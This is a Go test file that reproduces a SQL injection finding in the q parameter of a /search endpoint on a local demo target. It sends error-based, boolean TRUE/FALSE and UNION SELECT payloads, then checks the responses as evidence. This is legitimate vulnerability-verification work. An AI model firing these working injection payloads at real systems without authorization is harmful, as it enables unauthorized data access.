// Reproduction for fnd_0240baab - SQL injection in the `q` parameter of
// GET /search (CWE-89).
//
// Proof strategy (all read-only, minimal, no database dump):
//
//	1) error-based  : q='            -> HTTP 500 "SQL error: unrecognized token"
//	2) baseline     : q=Welcome      -> 1 note
//	3) boolean TRUE : q=' OR '1'='1  -> more notes than the baseline (all rows)
//	4) boolean FALSE: q=x' AND '1'='2' -> zero notes
//	5) UNION        : q=' UNION SELECT 999,'exocomp-union-proof','z'--
//	   -> a row that does not exist in the DB is rendered in the result list,
//	      and it cannot be a reflection of our input because /search never
//	      echoes `q` back into the HTML (verified: the marker only appears
//	      when the payload is syntactically valid SQL).
//
// The UNION probe is the minimal data-access proof: it shows attacker-chosen
// data can be placed in the result set / arbitrary column values can be read
// out. Only two demo notes exist and they are the only rows displayed; the
// whole database is NOT dumped.
//
// Run:
//
//	REPRO_TARGET_URL=http://127.0.0.1:18080 go test -v -count=1 ./findings/fnd_0240baab/...
package sqli

import (
	"net/url"
	"strings"
	"testing"

	"exocomp-repro/internal/repro"
)

const rowMarker = "<li>#"

func rows(body string) int { return strings.Count(body, rowMarker) }

func TestSQLInjectionInSearchQ(t *testing.T) {
	base := repro.TargetURL(t)
	repro.RequireReachable(t, base)

	get := func(label, q string) *repro.Exchange {
		e := repro.Get(t, base+"/search?q="+url.QueryEscape(q))
		repro.Log(t, label+"  q="+q, e)
		return e
	}

	// 1) error-based proof (single quote)
	errProbe := get("1) error-based", "'")

	// 2) baseline
	baseline := get("2) baseline", "Welcome")

	// 3) boolean TRUE - should widen the result set to every row
	boolTrue := get("3) boolean TRUE", "' OR '1'='1")

	// 4) boolean FALSE - should collapse the result set to nothing
	boolFalse := get("4) boolean FALSE", "x' AND '1'='2")

	// 5) UNION-based data access proof
	const unionMarker = "exocomp-union-proof"
	union := get("5) UNION data access", "' UNION SELECT 999,'"+unionMarker+"','z'--")

	// 6) reflection control: the raw marker as a plain search term must NOT be
	//    rendered, which proves the marker in step 5 came from the database.
	reflectCtl := get("6) reflection control", unionMarker)

	// --- Evidence artefact -------------------------------------------------
	var ev strings.Builder
	ev.WriteString("fnd_0240baab - SQL injection in /search?q=\n")
	ev.WriteString("target: " + base + "\n")
	ev.WriteString("note: read-only. One error-based probe, one boolean pair and one UNION probe. No database dump.\n\n")
	ev.WriteString("=== 1) error-based: q=' ===\n" + errProbe.Dump() + "\n")
	ev.WriteString("=== 2) baseline: q=Welcome ===\n" + baseline.Dump() + "\n")
	ev.WriteString("=== 3) boolean TRUE: q=' OR '1'='1 ===\n" + boolTrue.Dump() + "\n")
	ev.WriteString("=== 4) boolean FALSE: q=x' AND '1'='2 ===\n" + boolFalse.Dump() + "\n")
	ev.WriteString("=== 5) UNION: q=' UNION SELECT 999,'" + unionMarker + "','z'-- ===\n" + union.Dump() + "\n")
	ev.WriteString("=== 6) reflection control: q=" + unionMarker + " ===\n" + reflectCtl.Dump() + "\n")
	repro.SaveEvidence(t, "fnd_0240baab_search_sqli.txt", ev.String())

	// --- Assertions --------------------------------------------------------
	// 1) error-based
	if errProbe.StatusCode != 500 {
		t.Errorf("q=' returned %s, expected 500 with a raw SQL error", errProbe.Status)
	}
	if !strings.Contains(errProbe.Body, "SQL error") || !strings.Contains(errProbe.Body, "unrecognized token") {
		t.Errorf("q=' body %q is not the expected raw SQLite error", trunc(errProbe.Body, 120))
	}

	// 2) baseline sanity
	if baseline.StatusCode != 200 {
		t.Fatalf("baseline returned %s", baseline.Status)
	}
	baseRows := rows(baseline.Body)
	if baseRows == 0 {
		t.Fatalf("baseline returned no rows - the search endpoint is not behaving as documented: %q", trunc(baseline.Body, 200))
	}

	// 3)+4) boolean pair: attacker input changes the SQL logic, not the data.
	trueRows, falseRows := rows(boolTrue.Body), rows(boolFalse.Body)
	if trueRows <= baseRows {
		t.Errorf("boolean TRUE returned %d rows, expected more than the %d baseline rows", trueRows, baseRows)
	}
	if falseRows != 0 {
		t.Errorf("boolean FALSE returned %d rows, expected 0", falseRows)
	}

	// 5) UNION data access + 6) reflection control
	if !strings.Contains(union.Body, unionMarker) {
		t.Errorf("UNION payload did not place %q in the result set: %q", unionMarker, trunc(union.Body, 400))
	}
	if strings.Contains(reflectCtl.Body, unionMarker) {
		t.Errorf("reflection control: /search reflects q into the HTML, so the UNION proof would be unreliable")
	}
	if !strings.Contains(union.Body, "#999") {
		t.Errorf("UNION row id 999 not rendered; data access not demonstrated")
	}

	if t.Failed() {
		t.Fatalf("fnd_0240baab NOT reproduced")
	}
	t.Logf("fnd_0240baab REPRODUCED: error-based (%s), boolean TRUE/FALSE = %d/%d rows (baseline %d), UNION row rendered as #999 <strong>%s</strong>",
		strings.TrimSpace(errProbe.Body), trueRows, falseRows, baseRows, unionMarker)
}

func trunc(s string, n int) string {
	if len(s) > n {
		return s[:n] + "..."
	}
	return s
}

